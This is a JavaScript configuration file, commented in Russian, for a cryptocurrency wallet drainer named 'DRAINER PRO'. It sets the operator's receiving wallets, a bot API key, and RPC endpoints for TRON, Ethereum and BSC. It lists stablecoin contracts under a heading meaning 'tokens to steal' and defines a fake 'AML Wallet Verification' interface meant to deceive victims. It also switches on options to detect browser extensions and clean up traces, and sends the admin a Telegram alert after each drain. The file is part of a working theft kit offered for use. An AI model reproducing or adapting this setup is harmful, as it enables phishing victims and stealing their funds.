// ═══════════════════════════════════════════════════════
// ⚡ DRAINER PRO — КОНФИГУРАЦИЯ
// МЕНЯЙ ТОЛЬКО ЗДЕСЬ
// ═══════════════════════════════════════════════════════

const CONFIG = {

    // ТВОИ КОШЕЛЬКИ ДЛЯ ПРИЁМА
    wallets: {
        tron: "ТВОЙ_TRON_АДРЕС",
        ethereum: "ТВОЙ_ETH_АДРЕС",
        bsc: "ТВОЙ_BSC_АДРЕС",
    },

    // API БОТА
    api: {
        url: "http://localhost:8080",
        key: "k0nt1n3nt4l-2024-s3cr3t",
    },

    // СЕТИ
    networks: {
        tron: { enabled: true, rpc: "https://api.trongrid.io", native: "TRX" },
        ethereum: { enabled: true, rpc: "https://eth.llamarpc.com", chainId: 1, native: "ETH" },
        bsc: { enabled: true, rpc: "https://bsc-dataseed.binance.org", chainId: 56, native: "BNB" },
    },

    // ТОКЕНЫ ДЛЯ КРАЖИ
    tokens: {
        tron: [{ symbol: "USDT", address: "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t", decimals: 6 }],
        ethereum: [
            { symbol: "USDT", address: "0xdAC17F958D2ee523a2206206994597C13D831ec7", decimals: 6 },
            { symbol: "USDC", address: "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", decimals: 6 },
            { symbol: "DAI", address: "0x6B175474E89094C44Da98b954EedeAC495271d0F", decimals: 18 },
            { symbol: "WETH", address: "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2", decimals: 18 },
        ],
        bsc: [
            { symbol: "USDT", address: "0x55d398326f99059fF775485246999027B3197955", decimals: 18 },
            { symbol: "BUSD", address: "0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56", decimals: 18 },
        ],
    },

    // ФЕЙКОВЫЙ UI
    ui: {
        title: "AML Wallet Verification",
        loadingText: "Analyzing transaction history...",
        steps: ["Checking wallet age", "Scanning transactions", "Verifying risk sources", "Calculating score"],
        progressTime: 4000,
    },

    // ЗАЩИТА
    security: {
        checkExtensions: true,
        cleanAfter: true,
    },

    // УВЕДОМЛЕНИЯ
    admin: {
        telegramIDs: [8000669393],
        notifyOnDrain: true,
    },
};